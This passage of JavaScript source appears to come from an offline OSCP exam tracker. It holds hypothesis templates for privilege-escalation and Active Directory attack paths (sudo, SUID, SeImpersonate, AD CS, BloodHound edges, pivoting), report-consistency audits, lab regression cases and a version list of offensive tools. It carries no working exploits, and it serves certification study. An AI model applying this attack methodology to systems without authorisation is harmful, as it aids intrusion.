const v11SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v11SessionBase(includeSecrets);o.app='OSCP-V13';o.version=11;o.expertPrefs=expertPrefs;return o};
const v11RestoreBase=restoreV9Payload;restoreV9Payload=function(o){expertPrefs=o?.expertPrefs||{rotation:30,break:120};v11RestoreBase(o);targets=targets.map(upgradeV11Target);safeStoreSet(STORE+'expertPrefs',JSON.stringify(expertPrefs));renderAllV11()};

function renderAllV11(){renderAllV10();renderDebt();}
const v11Switch=switchView;switchView=function(id){v11Switch(id);if(id==='debtView')renderDebt()};

/* ===== V12 Exam Closer: hypotheses / correlation / consistency ===== */
window.__OSCP_CORE_STAGE__='v12';
function upgradeV12Target(t){
 t=upgradeV11Target(t);
 t.hypothesisState=plainRecord(t.hypothesisState)?t.hypothesisState:{};
 const allowed=new Set(['queued','validating','proven','killed','parked']);for(const [k,v] of Object.entries(t.hypothesisState)){if(!allowed.has(v))delete t.hypothesisState[k]}
 return t;
}
targets=targets.map(upgradeV12Target);
const v12NewTargetBase=newTarget;
newTarget=function(){return upgradeV12Target(v12NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v11 → v12 legacy migration block was deleted —
   state-migration.js runs first and already migrates v11 state to v16. */

function portSet(t){return new Set((t?.ports||[]).filter(p=>p.state!=='closed').map(p=>+p.port))}
function successfulCredsFor(t,svc){
 return credentials.filter(c=>['valid','admin'].includes(c.checks?.[t.id+'|'+svc]));
}
function hypothesisTemplates(t){
 if(!t)return[];
 const ps=portSet(t),out=[],add=(id,rank,title,evidence,prereqs,kill,next,tag)=>out.push({id,rank,title,evidence,prereqs,kill,next,tag});
 const web=[80,443,8000,8080,8443].some(p=>ps.has(p));
 if(web){
  const miss=uncoveredServices(t).find(x=>x.name==='WEB')?.missing.map(x=>x.label)||[];
  add('web-foothold',2,'Web application → foothold',
      [`Web service exposed${t.host?' as '+t.host:''}`, ...(hasSignal(t,'creds')?['Credential material exists']:[])],
      miss.length?miss:['Identify a concrete vulnerable input/auth/upload/config path'],
      'Minimum web coverage complete and no evidence-producing clue remains.',
      miss[0]||'Validate the single strongest web clue; avoid parallel random fuzzing.',
      '[WEB:ENUM]');
 }
 if(ps.has(445)){
  const valid=successfulCredsFor(t,'SMB'),admin=valid.filter(c=>c.checks[t.id+'|SMB']==='admin');
  if(valid.length||hasSignal(t,'creds'))add('smb-access',admin.length?1:2,'SMB credential → useful authorization / lateral access',
      [valid.length?`${valid.length} credential(s) already valid on SMB`:'Credential material exists', ...(admin.length?['Admin-capable SMB state recorded']:[])],
      admin.length?['Choose the least disruptive reproducible admin access path']:['Test credential × SMB and enumerate shares/admin authorization'],
      'Credentials fail or authenticate without useful authorization and no share/file/session evidence exists.',
      admin.length?'Bank/admin-path evidence or re-enumerate with the new identity.':'Validate credential on SMB now.',
      '[CREDS:FANOUT]');
 }
 if(ps.has(5985)||ps.has(5986)){
  const v=successfulCredsFor(t,'WINRM');if(v.length||hasSignal(t,'creds'))add('winrm-shell',v.length?1:2,'Credential → stable WinRM shell',
    [v.length?`${v.length} credential(s) validated for WinRM`:'WinRM exposed + credential available'],
    v.length?['Establish stable shell and immediately run Windows first-90-seconds']:['Validate remote-management authorization'],
    'Known credentials are valid elsewhere but WinRM authorization consistently fails.',
    v.length?'Obtain shell → local evidence → Windows privesc tree.':'Test credential on WinRM.',
    '[PORT:5985]');
 }
 if(ps.has(22)){
  const v=successfulCredsFor(t,'SSH');if(v.length||hasSignal(t,'creds'))add('ssh-shell',v.length?1:2,'Credential/key → SSH shell',
    [v.length?`${v.length} credential(s) validated for SSH`:'SSH exposed + credential material exists'],
    v.length?['Stable shell + local evidence + Linux first-90-seconds']:['Validate password/key/user against SSH'],
    'All plausible credential/key candidates are disproven.',
    v.length?'Obtain shell and re-enumerate locally.':'Test the best credential/key against SSH.',
    '[PORT:22]');
 }
 if(hasSignal(t,'seimp'))add('seimp',1,'SeImpersonate → SYSTEM',
    ['SeImpersonate/SeAssignPrimaryToken signal is marked'],
    ['Exact Windows build/context','Compatible service/RPC primitive','A harmless identity validation step'],
    'Privilege is not enabled in the actual shell or no compatible primitive exists for the confirmed environment.',
    'Confirm build + service context before choosing one compatible technique.',
    '[WIN:SEIMPERSONATE]');
 if(hasSignal(t,'sudo'))add('sudo',1,'sudo rule → root',
    ['sudo clue is marked'],
    ['Exact sudo rule','Allowed arguments/environment','Controllable behavior/dependency'],
    'Allowed command has no controllable execution/read/write primitive under its sudo context.',
    'Inspect exact sudo rule and prove one controllable primitive.',
    '[LINUX:SUDO]');
 if(hasSignal(t,'suid'))add('suid',1,'Custom/unusual SUID → privileged dependency control',
    ['SUID/custom-binary clue is marked'],
    ['Identify privileged execution behavior','Find controllable PATH/library/config/temp/input','Trigger'],
    'Tracing shows no attacker-controlled dependency or the binary drops effective privilege before controlled behavior.',
    'file → strings → ldd/readelf → strace/ltrace; name the exact controlled dependency.',
    '[LINUX:SUID]');
 if(hasSignal(t,'systemd'))add('scheduled',1,'Cron/systemd → root execution',
    ['root scheduled/service clue is marked'],
    ['Privileged actor','Writable executed dependency or config','Known trigger/timing'],
    'Privileged unit/job is not writable indirectly or cannot be triggered/naturally reached.',
    'Identify the exact root-executed file/config and prove write + trigger.',
    '[LINUX:SYSTEMD]');
 if(hasSignal(t,'bloodhound'))add('bh-edge',1,'BloodHound edge → controlled AD object/action',
    ['BloodHound edge is marked'],
    ['Exact source principal','Exact target object','Permission semantics','Reachable/authenticated execution path'],
    'Manual ACL/permission validation disproves the graph edge or the required action cannot be exercised.',
    'Validate the exact edge manually before changing any object.',
    '[AD:ACL]');
 if(hasSignal(t,'adcs'))add('adcs',1,'AD CS configuration → privilege path',
    ['AD CS clue is marked'],
    ['Enabled template/CA','Effective enrollment/control rights','Required EKU/mapping/config','Authentication outcome'],
    'Template/CA configuration or effective rights do not satisfy the specific path prerequisites.',
    'Run targeted Certipy enumeration and prove one exact vulnerable path before requesting/changing anything.',
    '[AD:ADCS]');
 if(hasSignal(t,'internal'))add('pivot',1,'Internal route → new attack surface',
    ['Internal subnet/service signal is marked'],
    ['Pivot host can reach subnet','Tunnel/session active','Correct route','Target service reachable through route'],
    'Pivot host itself cannot reach the destination or the route is not actually present.',
    'Prove reachability from pivot → route/tunnel → one internal host; then enumerate it as fresh.',
    '[PIVOT:FLOW]');
 return out.sort((a,b)=>a.rank-b.rank);
}
function hypothesisState(t,id){return t.hypothesisState?.[id]||'queued'}
function hypBadge(st){return `<span class="hypStatus h-${st}">${esc(st.toUpperCase())}</span>`}

/* Correlation */
function subnet24(ip){const a=parseIPv4(ip);return a?`${a[0]}.${a[1]}.${a[2]}.0/24`:''}
function correlationData(){
 const sharedProducts=[],prodMap=new Map();
 targets.forEach(t=>(t.ports||[]).forEach(p=>{const key=[p.service,p.product,p.version].filter(Boolean).join(' ').trim();if(!key)return;const arr=prodMap.get(key)||[];arr.push({t,p});prodMap.set(key,arr)}));
 for(const [k,arr] of prodMap)if(arr.length>1)sharedProducts.push({k,arr});
 const subMap=new Map();targets.forEach(t=>{const s=subnet24(t.ip);if(s){const a=subMap.get(s)||[];a.push(t);subMap.set(s,a)}});const subnets=[...subMap].filter(([s,a])=>a.length>1);
 const credReuse=[];
 credentials.forEach(c=>{const hits=[];targets.forEach(t=>V7_SERVICES.forEach(s=>{const st=c.checks?.[t.id+'|'+s];if(st==='valid'||st==='admin')hits.push({t,s,st})}));if(hits.length>1)credReuse.push({c,hits})});
 const userMap=new Map();credentials.forEach(c=>{const u=(c.user||'').toLowerCase();if(!u)return;const a=userMap.get(u)||[];a.push(c);userMap.set(u,a)});const repeatedUsers=[...userMap].filter(([u,a])=>a.length>1);
 return {sharedProducts,subnets,credReuse,repeatedUsers};
}

/* Consistency / bankability */
function explicitKnownOtherIPs(text,t){
 const known=new Set(targets.filter(x=>x.id!==t.id).map(x=>x.ip).filter(Boolean)),found=[];
 for(const m of String(text||'').matchAll(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g))if(known.has(m[0]))found.push(m[0]);
 return [...new Set(found)];
}
function reportCorpus(t){
 return [t.report?.title,t.report?.foothold,t.report?.privesc,t.report?.commands,t.report?.screens,t.report?.remediation,(t.journal||[]).map(j=>j.command+' '+(j.note||'')).join('\n')].filter(Boolean).join('\n');
}
function consistencyAudit(t){
 const a=[],add=(p,title,why)=>a.push({p,title,why});
 if(!t)return a;
 const corpus=reportCorpus(t),other=explicitKnownOtherIPs(corpus,t),closure=closureItems(t),missingClosure=closure.filter(x=>!x.ok);
 if((+t.pointsAwarded||0)>0&&missingClosure.length)add(0,'Awarded points are not fully banked',`${t.pointsAwarded} point(s) are recorded, but closure still misses: ${missingClosure.slice(0,5).map(x=>x.l).join('; ')}`);
 if(t.stage==='complete'&&missingClosure.length)add(0,'Target is marked complete with missing closure evidence',missingClosure.map(x=>x.l).join('; '));
 if(other.length)add(0,'Report/journal contains another known target IP',`Found ${other.join(', ')} while auditing ${t.ip||targetLabel(t)}. Verify this is intentional pivot context, not copied evidence.`);
 if(!t.ip)add(0,'Target IP is missing','A report/evidence packet without a canonical target IP is easy to mix up.');
 if(!t.report?.title)add(1,'Report title/finding is empty','Name the foothold/vulnerability clearly before export.');
 if(!t.report?.commands)add(1,'Reproduction command section is empty','Do not rely only on the journal; preserve the minimal reproducible chain in the report.');
 const placeholders=(corpus.match(/\b(?:TODO|TARGET|LHOST|LPORT|RHOST|PASSWORD|USERNAME|DC_IP)\b|<[^>\n]+>|\$[A-Z_]+/g)||[]);
 if(placeholders.length)add(1,'Unresolved placeholder/TODO remains in report material',[...new Set(placeholders)].slice(0,12).join(', '));
 const proofItems=evidenceVault.filter(e=>e.targetId===t.id&&(e.kind==='proof'||e.kind==='local-proof'));
 if((t.status.local||t.status.foothold)&&!proofItems.some(e=>e.kind==='local-proof'))add(1,'No local-proof file registered in Evidence list','Register/hash the local evidence file/screenshot so the manifest matches the closure state.');
 if((t.status.privesc||t.status.proof)&&!proofItems.some(e=>e.kind==='proof'))add(0,'No proof-class evidence file registered','Root/SYSTEM is recorded but Evidence list has no proof-class entry.');
 if(proofItems.some(e=>!e.ipVisible))add(1,'Proof-class evidence has unconfirmed target IP visibility','Evidence list contains proof/local-proof entries where IP-visible is not confirmed.');
 if(proofItems.some(e=>!e.proofVisible))add(1,'Proof-class evidence has unconfirmed proof visibility','Evidence list contains proof/local-proof entries where proof-visible is not confirmed.');
 if((t.journal||[]).length===0)add(2,'Command Journal is empty','Import transcript/history so reporting does not depend on memory.');
 const cov=coverageStats(t);if(cov.total&&cov.pct<60&&t.stage!=='complete')add(2,'Service coverage is still thin',`Minimum service coverage is ${cov.pct}%. This may be fine if a strong validated path exists; otherwise obvious enumeration may still be missing.`);
 if(!a.length)add(9,'No deterministic consistency problem detected','Still manually verify screenshots, flag submissions, control-panel state and the official reporting requirements.');
 return a.sort((x,y)=>x.p-y.p);
}
function bankability(t){
 if(!t)return 0;let score=100;const issues=consistencyAudit(t);issues.forEach(x=>{if(x.p===0)score-=25;else if(x.p===1)score-=12;else if(x.p===2)score-=5});return Math.max(0,score);
}
function pointsAtRisk(){
 const total=targets.reduce((n,t)=>n+(+t.pointsAwarded||0),0),atRisk=targets.filter(t=>(+t.pointsAwarded||0)>0&&closureItems(t).some(x=>!x.ok)).reduce((n,t)=>n+(+t.pointsAwarded||0),0),completeRisk=targets.filter(t=>t.stage==='complete'&&consistencyAudit(t).some(x=>x.p===0)).length,unbanked=targets.filter(t=>(t.status.foothold||t.status.privesc)&&closureItems(t).some(x=>!x.ok)).length;
 return {total,atRisk,completeRisk,unbanked};
}

/* Operator enhancements */
function parkDecision(t){
 if(!t)return{go:false,title:'No target',why:'Add/select a target.'};
 const q=attentionQueue(t),p0=q.some(x=>x.p===0),high=(t.findings||[]).some(f=>f.confidence==='high')||hypothesisTemplates(t).some(h=>h.rank===1&&['queued','validating'].includes(hypothesisState(t,h.id)));
 const age=Math.floor((Date.now()-(t.lastActivity||Date.now()))/60000),rot=+expertPrefs.rotation||30;
 const exact=(t.next||[]).filter(Boolean).length>0;
 if(p0)return{go:false,title:'DO NOT PARK YET',why:'Bank evidence/points first. P0 closure work exists.'};
 if(high&&exact)return{go:false,title:'CONTINUE ONE VALIDATION',why:'A high-signal path exists and you have an explicit next action. Validate that prerequisite, then reassess.'};
 if(age>=rot&&!exact)return{go:true,title:'ROTATE / PARK',why:`No recorded state change for ${age} minutes and no explicit next action is written.`};
 if(!high&&uncoveredServices(t).length===0)return{go:true,title:'PARK IS REASONABLE',why:'No high-signal path remains and minimum imported-service coverage has no obvious gap.'};
 return{go:false,title:'CONTINUE METHODICALLY',why:'Either coverage debt or a concrete hypothesis remains. Work one evidence-producing action at a time.'};
}

/* Report audit summary */
const v12ReportBase=renderReport;renderReport=function(){v12ReportBase();};

/* Session state */
const v12SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v12SessionBase(includeSecrets);o.app='OSCP-V13';o.version=12;return o};
const v12RestoreBase=restoreV9Payload;restoreV9Payload=function(o){v12RestoreBase(o);targets=targets.map(upgradeV12Target);renderAllV12()};

function renderAllV12(){renderAllV11();}
const v12Switch=switchView;switchView=function(id){v12Switch(id);};

/* ===== V13 Battle-Tested: sanity / regression / freshness ===== */
window.__OSCP_CORE_STAGE__='v13';
const V13_RULE_DEFAULT='2026-09-23';
const V13_TOOL_SNAPSHOTS=[
 {name:'NetExec / nxc',verified:'2026-09-16',tag:'[CREDS:FANOUT]',maxDays:90},
 {name:'BloodHound CE',verified:'2026-09-16',tag:'[AD:BLOODHOUND]',maxDays:90},
 {name:'Impacket Kali wrappers',verified:'2026-09-16',tag:'[AD:KERBEROS]',maxDays:90},
 {name:'Certipy command family',verified:'2026-09-16',tag:'[AD:ADCS]',maxDays:60},
 {name:'Ligolo-ng v0.9.1 managed syntax',verified:'2026-09-16',tag:'[PIVOT:LIGOLO]',maxDays:60},
 /* R2-929: the tooling desk itself is a watchdog item, so its 3 Oct 2026
    review ages visibly instead of sitting as a stale line on the desk. */
 {name:'Tooling desk — Best Tools 2026 (penelope, RustHound-CE, smbclient-ng, RustScan, bernese, credhunt, lpehunt, lfihunt, DonPAPI, Snaffler, SOAPHound, adidnsdump, katana, goshs, mitm6, LaZagne)',verified:'2026-12-21',tag:'[TOOLING:2026]',maxDays:90}
];
let freshnessState=safeStoredRecord(STORE+'freshness',{rulesVerified:V13_RULE_DEFAULT});
let preExamState=safeStoredRecord(STORE+'preExam',{});
let regressionResults=[];

function upgradeV13Target(t){return upgradeV12Target(t)}
targets=targets.map(upgradeV13Target);

/* R2 #476 (3 Dec 2026): the v12 → v13 legacy migration block was deleted —
   state-migration.js runs first and already migrates v12 state to v16. */

/* Missed-edge detector */
function sanityIssues(t){
 const out=[],add=(p,title,why,action='',tag='')=>out.push({p,title,why,action,tag});
 if(!t)return out;
 const ps=portSet(t),dcLike=ps.has(53)&&ps.has(88)&&ps.has(389)&&ps.has(445),web=(t.ports||[]).some(p=>p.state!=='closed'&&canonicalServiceName(p)==='WEB');
 if(dcLike&&!['dc','ad-member'].includes(t.role))add(1,'DC-like service cluster but role is not AD/DC','53 + 88 + 389 + 445 strongly indicates AD/DC context.','Switch to AD methodology and verify domain/DC/DNS/time.','[AD:FLOW]');
 if(web&&!hasSignal(t,'web'))add(2,'Web ports imported but Web surface signal is missing','The workspace state underrepresents an exposed web surface.','Mark web signal and finish minimum web coverage.','[WEB:ENUM]');
 if((ps.has(445)||ps.has(5985)||ps.has(3389)||ps.has(22))&&credentials.length&&credentialDebts().some(d=>d.t.id===t.id))add(1,'Credential material exists with untested relevant service(s)','A credential is sitting next to a reachable service without a recorded validation result.','Open Credential Debt and clear the highest-value test.','[CREDS:FANOUT]');
 if(t.status.privesc&&!t.status.proof)add(0,'PrivEsc/root state exists but proof is not banked','The technical objective may be achieved, but proof closure is incomplete.','Stop attacking and complete proof submission/evidence now.','[EVIDENCE:PACKET]');
 if(t.status.local&&!t.status.foothold)add(1,'local.txt state exists without foothold state','The state model is contradictory; local proof normally implies a foothold.','Correct workspace state before relying on automation.','[EVIDENCE:PACKET]');
 if(t.status.proof&&!t.status.privesc)add(1,'proof.txt state exists without privesc state','The state model says proof is obtained without privileged access.','Correct target state / evidence relationship.','[EVIDENCE:PACKET]');
 if((+t.pointsPossible||0)>0&&(+t.pointsAwarded||0)>(+t.pointsPossible||0))add(0,'Awarded points exceed possible points','Exam board state is internally inconsistent.','Correct the board before using points-at-risk calculations.','');
 if((t.findings||[]).some(f=>f.confidence==='exploited')&&!(t.path||[]).some(p=>p.result==='success'))add(1,'Exploited finding has no successful attack-path step','You recorded exploitation without preserving the path that produced it.','Add the successful path step while context is fresh.','');
 const proven=Object.entries(t.hypothesisState||{}).filter(([,v])=>v==='proven').map(([k])=>k);
 if(proven.length&&!((t.path||[]).some(p=>p.result==='success')||t.status.foothold||t.status.privesc))add(1,'Hypothesis marked proven but access/path state did not change','“Proven” should correspond to evidence, access, or a successful controlled primitive.','Record the resulting path/evidence or downgrade hypothesis state.','');
 const validCred=credentials.some(c=>V7_SERVICES.some(s=>['valid','admin'].includes(c.checks?.[t.id+'|'+s])));
 if(validCred&&!hasSignal(t,'creds'))add(2,'Validated credential state exists but credential signal is missing','Decision engine may under-prioritize credential reuse because the signal is absent.','Mark credential signal / re-render debt queue.','[CREDS:FANOUT]');
 if(t.role==='dc'&&!dcLike)add(2,'Target is marked DC but classic DC service cluster is incomplete','This may be valid, but verify the role was not copied from another target.','Confirm domain role with actual host/domain evidence.','[AD:FLOW]');
 if(t.stage==='complete'&&bankability(t)<90)add(0,'Target marked complete with low bankability',`Current bankability is ${bankability(t)}%.`,'Open Report Consistency and fix P0/P1 issues before counting it.','');
 if((t.ports||[]).length&&coverageStats(t).total&&coverageStats(t).pct===0)add(1,'Imported services but no minimum coverage detected','Your journal/state does not show any of the minimum per-service checks.','Run only the missing minimum checks before deeper exploitation.','');
 if((t.path||[]).some(p=>p.type==='lateral'&&p.result==='success')&&!hasSignal(t,'internal'))add(2,'Successful lateral/pivot path exists without internal-network signal','The decision engine may fail to prioritize new attack surface.','Mark internal/pivot signal and re-enumerate the new host/network.','[PIVOT:FLOW]');
 if(!out.length)add(9,'No deterministic contradiction detected','This is a sanity check, not proof that enumeration or reasoning is complete.','','');
 return out.sort((a,b)=>a.p-b.p);
}

/* Freshness */
function utcDay(s){const d=new Date(s+'T00:00:00Z');return Number.isNaN(+d)?null:d}
function ageDays(s){const d=utcDay(s);return d?Math.max(0,Math.floor((Date.now()-d.getTime())/86400000)):99999}
function freshnessLevel(age,max){return age<=Math.floor(max/2)?'good':age<=max?'warn':'bad'}
function freshnessHTML(name,verified,max,detail=''){
 const age=ageDays(verified),level=freshnessLevel(age,max),pct=Math.min(100,age/max*100);
 return `<div class="freshItem"><div class="row" style="justify-content:space-between"><b>${esc(name)}</b><span class="guardStatus ${level==='good'?'ok':level==='warn'?'warn':'bad'}">${age}d old</span></div><div class="tiny">Verified ${esc(verified)} · warning threshold ${max} days${detail?' · '+esc(detail):''}</div><div class="freshBar" style="margin-top:7px"><div class="fresh${level[0].toUpperCase()+level.slice(1)}" style="width:${pct}%"></div></div></div>`;
}
const PRE_EXAM_ITEMS=[
 ['rules','Official OffSec Exam Guide/FAQ rechecked recently'],
 ['validator','Built-in functional self-tests and methodology regressions passed'],
 ['preflight','Kali tool preflight imported/reviewed'],
 ['scope','Scope allowlist configured'],
 ['lhost','Correct VPN/LHOST configured'],
 ['backup','Session backup exported and test-restored'],
 ['browser','Console opened offline on the proctored exam host'],
 ['devices','Phone/tablet/other electronic devices removed or put away; no extra unshared monitor/TV'],
 ['proof','Proof/screenshot closure requirements reviewed'],
 ['clock','System clock/timezone sane'],
 ['quickcard','Simple Exam / Decision Desk opens offline and is searchable']
];

/* Real-engine regression harness */
const REGRESSION_CASES=[
 {name:'Root obtained but proof not banked',expect:'attention:Bank proof evidence now',target:{ip:'10.0.0.1',role:'linux',stage:'evidence',status:{tcp:true,foothold:true,privesc:true,proof:false},signals:['linux-shell'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'attention',contains:'Bank proof evidence now'},
 {name:'Linux sudo clue creates rank-1 hypothesis',expect:'hypothesis:[LINUX:SUDO]',target:{ip:'10.0.0.2',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','sudo'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'hyp',contains:'[LINUX:SUDO]'},
 {name:'Custom SUID creates rank-1 hypothesis',expect:'hypothesis:[LINUX:SUID]',target:{ip:'10.0.0.3',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','suid'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'hyp',contains:'[LINUX:SUID]'},
 {name:'SeImpersonate creates rank-1 hypothesis',expect:'hypothesis:[WIN:SEIMPERSONATE]',target:{ip:'10.0.0.4',role:'windows',status:{tcp:true,foothold:true},signals:['windows-shell','seimp'],ports:[{port:5985,proto:'tcp',state:'open',service:'wsman'}]},check:'hyp',contains:'[WIN:SEIMPERSONATE]'},
 {name:'DC-like ports with wrong role are caught',expect:'sanity:DC-like service cluster',target:{ip:'10.0.0.5',role:'windows',status:{tcp:true},signals:[],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'sanity',contains:'DC-like service cluster'},
 {name:'Web port without web signal is caught',expect:'sanity:Web ports imported',target:{ip:'10.0.0.6',role:'unknown',status:{tcp:true},signals:[],ports:[{port:80,proto:'tcp',state:'open',service:'http'}]},check:'sanity',contains:'Web ports imported'},
 {name:'Complete target with missing closure is P0',expect:'audit:marked complete',target:{ip:'10.0.0.7',role:'linux',stage:'complete',status:{tcp:true,foothold:true,privesc:true},signals:['linux-shell'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'audit',contains:'marked complete'},
 {name:'Points greater than possible are caught',expect:'sanity:Awarded points exceed possible',target:{ip:'10.0.0.8',role:'unknown',pointsPossible:10,pointsAwarded:20,status:{tcp:true},signals:[],ports:[]},check:'sanity',contains:'Awarded points exceed possible'},
 {name:'Proven hypothesis without access is caught',expect:'sanity:Hypothesis marked proven',target:{ip:'10.0.0.9',role:'linux',status:{tcp:true},signals:['sudo'],hypothesisState:{sudo:'proven'},ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'sanity',contains:'Hypothesis marked proven'},
 {name:'Internal signal creates pivot hypothesis',expect:'hypothesis:[PIVOT:FLOW]',target:{ip:'10.0.0.10',role:'pivot',status:{tcp:true,foothold:true},signals:['internal'],ports:[]},check:'hyp',contains:'[PIVOT:FLOW]'},
 {name:'BloodHound signal creates ACL hypothesis',expect:'hypothesis:[AD:ACL]',target:{ip:'10.0.0.11',role:'dc',status:{tcp:true},signals:['bloodhound'],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'hyp',contains:'[AD:ACL]'},
 {name:'AD CS signal creates ADCS hypothesis',expect:'hypothesis:[AD:ADCS]',target:{ip:'10.0.0.12',role:'dc',status:{tcp:true},signals:['adcs'],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'hyp',contains:'[AD:ADCS]'},
 {name:'Root with P0 does not park',expect:'park:DO NOT PARK',target:{ip:'10.0.0.13',role:'windows',status:{tcp:true,foothold:true,privesc:true,proof:false},signals:['windows-shell'],ports:[{port:5985,proto:'tcp',state:'open',service:'wsman'}]},check:'park',contains:'DO NOT PARK'},
 {name:'Thin imported coverage is audit-visible',expect:'audit:coverage is still thin',target:{ip:'10.0.0.14',role:'web',status:{tcp:true},signals:['web'],ports:[{port:80,proto:'tcp',state:'open',service:'http'},{port:22,proto:'tcp',state:'open',service:'ssh'}],journal:[]},check:'audit',contains:'coverage is still thin'},
 {name:'local state without foothold is contradiction',expect:'sanity:local.txt state exists',target:{ip:'10.0.0.15',role:'linux',status:{tcp:true,local:true,foothold:false},signals:[],ports:[]},check:'sanity',contains:'local.txt state exists'},
 {name:'proof state without privesc is contradiction',expect:'sanity:proof.txt state exists',target:{ip:'10.0.0.16',role:'windows',status:{tcp:true,proof:true,privesc:false},signals:[],ports:[]},check:'sanity',contains:'proof.txt state exists'},
 {name:'Exploited finding without path is caught',expect:'sanity:Exploited finding has no successful',target:{ip:'10.0.0.17',role:'linux',status:{tcp:true},signals:[],findings:[{title:'x',confidence:'exploited'}],ports:[]},check:'sanity',contains:'Exploited finding has no successful'},
 {name:'Scheduled Linux signal creates systemd hypothesis',expect:'hypothesis:[LINUX:SYSTEMD]',target:{ip:'10.0.0.18',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','systemd'],ports:[]},check:'hyp',contains:'[LINUX:SYSTEMD]'}
];
function regressionTarget(raw){
 const t=upgradeV13Target({id:'reg-'+Math.random(),host:'',notes:'',next:['','',''],findings:[],path:[],evidence:{},report:{title:'',foothold:'',privesc:'',commands:'',screens:'',remediation:''},journal:[],hypothesisState:{},pointsPossible:0,pointsAwarded:0,...raw});
 t.status={...(raw.status||{})};t.signals=[...(raw.signals||[])];t.ports=[...(raw.ports||[])];t.findings=[...(raw.findings||[])];t.path=[...(raw.path||[])];t.journal=[...(raw.journal||[])];t.hypothesisState={...(raw.hypothesisState||{})};return t;
}
function evaluateRegression(tc){
 const saved={targets,credentials,evidenceVault,activeTargetId};
 try{
  const t=regressionTarget(tc.target);targets=[t];credentials=[];evidenceVault=[];activeTargetId=t.id;
  let observed='';
  if(tc.check==='hyp')observed=hypothesisTemplates(t).map(x=>x.tag+' '+x.title).join(' | ');
  else if(tc.check==='audit')observed=consistencyAudit(t).map(x=>x.title).join(' | ');
  else if(tc.check==='sanity')observed=sanityIssues(t).map(x=>x.title).join(' | ');
  else if(tc.check==='park')observed=parkDecision(t).title+' '+parkDecision(t).why;
  else if(tc.check==='attention')observed=attentionQueue(t).map(x=>x.title).join(' | ');
  const pass=observed.toLowerCase().includes(tc.contains.toLowerCase());return {pass,observed};
 }finally{targets=saved.targets;credentials=saved.credentials;evidenceVault=saved.evidenceVault;activeTargetId=saved.activeTargetId}
}
function runRegressionSuite(){
 regressionResults=REGRESSION_CASES.map((tc,i)=>({...tc,...evaluateRegression(tc),i:i+1}));
}

/* Operator integrations */

/* Session payload */
const v13SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v13SessionBase(includeSecrets);o.app='OSCP-V13';o.version=13;o.freshnessState=freshnessState;o.preExamState=preExamState;return o};
const v13RestoreBase=restoreV9Payload;restoreV9Payload=function(o){freshnessState=o?.freshnessState||{rulesVerified:V13_RULE_DEFAULT};preExamState=o?.preExamState||{};v13RestoreBase(o);targets=targets.map(upgradeV13Target);safeStoreSet(STORE+'freshness',JSON.stringify(freshnessState));safeStoreSet(STORE+'preExam',JSON.stringify(preExamState));renderAllV13()};

function renderAllV13(){renderAllV12();}
const v13Switch=switchView;switchView=function(id){v13Switch(id);};

/* ===== V14 Exam-Hardened Layer ===== */
window.__OSCP_CORE_STAGE__='v14';
let examClock=safeStoredRecord(STORE+'examClock',{start:''});
let revertState=safeStoredRecord(STORE+'revertState',{bankUsed:0,resetUsed:false,ledger:[]});
function normalizeRevertState(v){v=plainRecord(v)?v:{};return{...v,bankUsed:Number.isFinite(+v.bankUsed)?Math.min(24,Math.max(0,+v.bankUsed)):0,resetUsed:!!v.resetUsed,ledger:Array.isArray(v.ledger)?v.ledger.filter(plainRecord):[]}}
revertState=normalizeRevertState(revertState);
let submissionState=safeStoredRecord(STORE+'submissionState',{});

const V16_TOOL_REF=[
 {keys:['nxc','netexec'],name:'NetExec / nxc',version:'1.5.1',verified:'2026-09-16',note:'Stable release. Do not use spider_plus on versions below 1.5.1; core workflows do not require it.'},
 {keys:['bloodhound'],name:'BloodHound CE',version:'upstream stable 9.7.1 / Kali rolling 9.7.0~rc4',verified:'2026-09-23',note:'Upstream CE and Kali packaging differ. Use the installed local workflow as authority and do not upgrade a known-good exam stack merely to chase a version.'},
 {keys:['bloodhound-ce-python'],name:'BloodHound CE Python collector',version:'1.9.1',verified:'2026-08-31',note:'CE-specific collector; do not confuse with legacy bloodhound-python.'},
{keys:['rusthound-ce'],name:'RustHound-CE',version:'local -V/-h',verified:'2026-09-12',note:'Cross-platform BloodHound CE collector; use as an alternative to SharpHound or bloodhound-ce-python when it fits the foothold.'},
 {keys:['certipy','certipy-ad'],name:'Certipy AD',version:'5.1.0',verified:'2026-09-16',note:'Current stable command family; installed certipy -h/-v remains authoritative.'},
 {keys:['ligolo-proxy','ligolo-agent'],name:'Ligolo-ng',version:'0.9.1',verified:'2026-09-16',note:'Prefer certificate fingerprint validation; ignore-cert is debug fallback.'},
 {keys:['impacket','impacket-psexec'],name:'Impacket',version:'0.13.1',verified:'2026-09-16',note:'Stable release. Use Kali impacket-* wrappers; GetUserSPNs -no-rc4 is an AES fallback and dpapidump is privileged/late-stage.'},
 {keys:['evil-winrm'],name:'Evil-WinRM',version:'3.9',verified:'2026-05-25',note:'PowerShell Core/PSSession counts as an interactive shell per OffSec FAQ.'},
 {keys:['xfreerdp','xfreerdp3'],name:'FreeRDP',version:'3.30.0',verified:'2026-08-25',note:'Kali FreeRDP 3.30.0; xfreerdp3 transitional binary may exist.'},
 {keys:['chisel'],name:'Chisel',version:'1.12.0',verified:'2026-08-25',note:'Kali common binaries currently show 1.12.0-rc3.'},
 {keys:['enum4linux-ng'],name:'enum4linux-ng',version:'1.3.10',verified:'2026-09-06',note:'Current Kali package; prefer structured -oA output over the legacy wrapper.'},
 {keys:['smbmap'],name:'SMBMap',version:'1.10.7',verified:'2026-09-06',note:'Use for share permissions/content; validate access with smbclient.'},
